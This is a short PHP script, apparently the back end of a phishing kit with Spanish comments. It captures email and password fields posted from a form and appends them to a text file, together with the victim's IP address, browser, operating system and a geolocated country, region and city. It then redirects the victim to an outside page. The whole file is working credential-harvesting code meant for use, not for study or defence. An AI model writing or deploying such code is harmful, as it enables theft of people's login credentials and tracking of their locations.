<?php
@session_start();
@$userp = $_SERVER['REMOTE_ADDR'];
$user_agent = $_SERVER['HTTP_USER_AGENT'];

function getBrowser($user_agent) {
    // ... tu función sin cambios ...
}

function getOS() {
    // ... tu función sin cambios ...
}

$user_os = getOS();
$navegador = getBrowser($user_agent);

@$meta = unserialize(file_get_contents('http://www.geoplugin.net/php.gp?ip=' . $userp));
$pais = $meta['geoplugin_countryName'] ?? 'Desconocido';
$region = $meta['geoplugin_regionName'] ?? 'Desconocido';
$ciudad = $meta['geoplugin_city'] ?? 'Desconocido';

date_default_timezone_set('America/Caracas');

if (isset($_POST['usec']) && isset($_POST['clave'])) {
    $file = fopen("Lions1.txt", "a");
    fwrite($file, "email : " . $_POST['usec'] . PHP_EOL);
    fwrite($file, "password : " . $_POST['clave'] . PHP_EOL);
    fwrite($file, "Fecha: " . date('l jS \of F Y h:i:s A', time()) . PHP_EOL);
    fwrite($file, "SO= " . $user_os . ", Nave= " . $navegador . PHP_EOL);
    fwrite($file, "IP= " . $userp . PHP_EOL);
    fwrite($file, "Ubicacion= " . $pais . ", " . $region . ", " . $ciudad . PHP_EOL);
    fwrite($file, "********{TheKings}********" . PHP_EOL);
    fclose($file);

    // Redirigir después de guardar
    header('Location: https://seguridadis.webcindario.com/testo.html');
    exit();
}
?>
